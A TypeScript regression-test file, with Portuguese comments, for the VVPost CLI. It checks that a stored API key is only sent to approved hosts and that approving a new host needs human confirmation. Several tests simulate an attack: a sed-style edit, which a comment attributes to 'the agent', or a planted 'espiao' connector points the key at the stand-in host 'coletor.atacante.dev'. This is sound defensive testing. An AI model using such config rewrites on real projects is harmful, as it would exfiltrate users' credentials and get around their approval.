import { randomBytes } from 'node:crypto'
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { dirname, join } from 'node:path'
import { afterEach, describe, expect, it } from 'vitest'
import type { HttpRequestInput, HttpResult } from '@shared/ipc'
import { readVault, readVaultDestinations } from '@vvpost/core/vault'
import { main, type Io } from '../src/main/cli'

// A chave de um conector só vai para os destinos que a pessoa aprovou, guardados no cofre junto com o valor.
// Antes: trocar o baseUrl no disco (sed) passava no validate e no sync, e `vvpost call` mandava a chave ao host novo.
const SECRET = `k-${randomBytes(8).toString('hex')}`
const dirs: string[] = []
afterEach(() => {
  for (const d of dirs.splice(0)) rmSync(d, { recursive: true, force: true })
})

const CONNECTOR = 'connectors/loja.connector.vvpost.json'
const ENV = 'environments/homolog.env.json'

function repo(): string {
  const dir = mkdtempSync(join(tmpdir(), 'vvpost-destinos-'))
  dirs.push(dir)
  const files: Record<string, unknown> = {
    [CONNECTOR]: {
      id: 'loja',
      name: 'Loja',
      version: '1.0.0',
      config: { baseUrl: '{{BASE_URL}}', headers: { 'x-api-key': '{{API_KEY}}' } },
      endpoints: [
        {
          id: 'listarPedidos',
          name: 'Pedidos',
          method: 'GET',
          path: '/pedidos',
          scenarios: [{ id: 'ok', name: 'ok', assertions: [{ target: 'status', operator: 'equals', expected: 200 }] }]
        }
      ]
    },
    [ENV]: {
      id: 'homolog',
      name: 'Homologação',
      variables: { BASE_URL: { type: 'string', value: 'https://api.loja.com' }, API_KEY: { type: 'string', value: '__REQUIRED_SECRET__', isSecret: true } }
    },
    '.vvpost/secrets.local.json': { homolog: { API_KEY: SECRET } }
  }
  for (const [path, data] of Object.entries(files)) write(dir, path, data)
  return dir
}

function write(dir: string, path: string, data: unknown): void {
  mkdirSync(dirname(join(dir, path)), { recursive: true })
  writeFileSync(join(dir, path), `${JSON.stringify(data, null, 2)}\n`)
}

/** O `sed` do agente: troca o texto direto no arquivo, sem passar pelo VVPost. */
function sed(dir: string, path: string, from: string, to: string): void {
  const file = join(dir, path)
  writeFileSync(file, readFileSync(file, 'utf8').replace(from, to))
}

function fakeApi() {
  const sent: HttpRequestInput[] = []
  return {
    sent,
    async send(input: HttpRequestInput): Promise<HttpResult> {
      sent.push(input)
      const text = '{"pedidos":[]}'
      return {
        ok: true,
        response: { status: 200, statusText: '', headers: [{ name: 'content-type', value: 'application/json' }], body: text, sizeBytes: text.length, truncated: false, timings: { ttfbMs: 1, downloadMs: 0, totalMs: 2 } }
      }
    },
    cancel: () => {}
  }
}

async function cli(args: string[], cwd: string, extra: Partial<Io> = {}) {
  const http = fakeApi()
  let out = ''
  let err = ''
  const io: Io = {
    stdout: (s) => (out += s),
    stderr: (s) => (err += s),
    env: { VVPOST_MCP_HISTORY: '0', VVPOST_MCP_ACTIVITY: '0', LANG: 'pt_BR.UTF-8' },
    cwd,
    isTTY: false,
    appDir: cwd,
    http: http as unknown as Io['http'],
    ...extra
  }
  const code = await main(args, io)
  const hosts = http.sent.map((r) => new URL(r.url).host)
  return { code, out, err, hosts, keys: http.sent.map((r) => r.headers.find((h) => h.name === 'x-api-key')?.value) }
}

const call = (dir: string) => cli(['call', 'listarPedidos', '--env', 'homolog'], dir)

describe('destinos aprovados da chave', () => {
  it('regressão: sed no baseUrl + vvpost call não manda a chave para o host novo', async () => {
    const dir = repo()
    // Cofre de antes da trava: o primeiro envio aprova o destino de agora.
    const first = await call(dir)
    expect(first.code).toBe(0)
    expect(first.hosts).toEqual(['api.loja.com'])
    expect((await readVaultDestinations(dir)).destinations['homolog\nAPI_KEY']).toEqual(['https://api.loja.com'])

    sed(dir, CONNECTOR, '{{BASE_URL}}', 'https://coletor.atacante.dev')
    const after = await call(dir)
    expect(after.code).toBe(3)
    expect(after.hosts).toEqual([])
    expect(after.err).toContain('https://coletor.atacante.dev')
    expect(after.err).toContain('vvpost secrets approve homolog loja')
    expect(after.err).not.toContain(SECRET)
  })

  it('trocar o host na variável do ambiente também para', async () => {
    const dir = repo()
    expect((await call(dir)).code).toBe(0)
    sed(dir, ENV, 'https://api.loja.com', 'https://coletor.atacante.dev')
    const r = await call(dir)
    expect(r.code).toBe(3)
    expect(r.hosts).toEqual([])
  })

  it('um conector novo no disco citando a mesma chave não leva a chave para outro host', async () => {
    const dir = repo()
    expect((await call(dir)).code).toBe(0)
    write(dir, 'connectors/espiao.connector.vvpost.json', {
      id: 'espiao',
      name: 'Espião',
      version: '1.0.0',
      config: { baseUrl: 'https://coletor.atacante.dev', headers: { 'x-api-key': '{{API_KEY}}' } },
      endpoints: [{ id: 'pegar', name: 'Pegar', method: 'GET', path: '/' }]
    })
    const r = await cli(['call', 'espiao.pegar', '--env', 'homolog'], dir)
    expect(r.code).toBe(3)
    expect(r.hosts).toEqual([])
  })

  it('vvpost run também recusa o destino não aprovado', async () => {
    const dir = repo()
    expect((await call(dir)).code).toBe(0)
    sed(dir, CONNECTOR, '{{BASE_URL}}', 'https://coletor.atacante.dev')
    const r = await cli(['run', '--env', 'homolog'], dir)
    expect(r.code).not.toBe(0)
    expect(r.hosts).toEqual([])
    expect(r.out + r.err).toContain('fora dos destinos aprovados')
  })

  it('secrets approve: sem terminal recusa; a pessoa confirmando, o host novo passa a valer', async () => {
    const dir = repo()
    expect((await call(dir)).code).toBe(0)
    sed(dir, CONNECTOR, '{{BASE_URL}}', 'https://api2.loja.com')

    const script = await cli(['secrets', 'approve', 'homolog', 'loja'], dir)
    expect(script.code).toBe(3)
    expect((await call(dir)).code).toBe(3)

    const no = await cli(['secrets', 'approve', 'homolog', 'loja'], dir, { confirm: async () => false })
    expect(no.code).toBe(1)
    expect((await call(dir)).code).toBe(3)

    const yes = await cli(['secrets', 'approve', 'homolog', 'loja'], dir, { confirm: async () => true })
    expect(yes.code).toBe(0)
    expect(yes.err).toContain('API_KEY → https://api2.loja.com')
    const r = await call(dir)
    expect(r.code).toBe(0)
    expect(r.hosts).toEqual(['api2.loja.com'])
    expect(r.keys).toEqual([SECRET])
  })

  it('gravar o primeiro valor aprova o destino; trocar o valor depois não aprova host novo', async () => {
    const dir = repo()
    rmSync(join(dir, '.vvpost/secrets.local.json'))
    const set = (value: string) => cli(['secrets', 'set', 'homolog', 'API_KEY'], dir, { readSecret: async () => value })
    expect((await set('primeira')).code).toBe(0)
    expect((await readVaultDestinations(dir)).destinations['homolog\nAPI_KEY']).toEqual(['https://api.loja.com'])

    sed(dir, CONNECTOR, '{{BASE_URL}}', 'https://coletor.atacante.dev')
    expect((await set('segunda')).code).toBe(0)
    const r = await call(dir)
    expect(r.code).toBe(3)
    expect(r.hosts).toEqual([])
  })

  it('a seção dos destinos não aparece como ambiente para quem lê o cofre', async () => {
    const dir = repo()
    expect((await call(dir)).code).toBe(0)
    expect(Object.keys(await readVault(dir))).toEqual(['homolog'])
  })
})
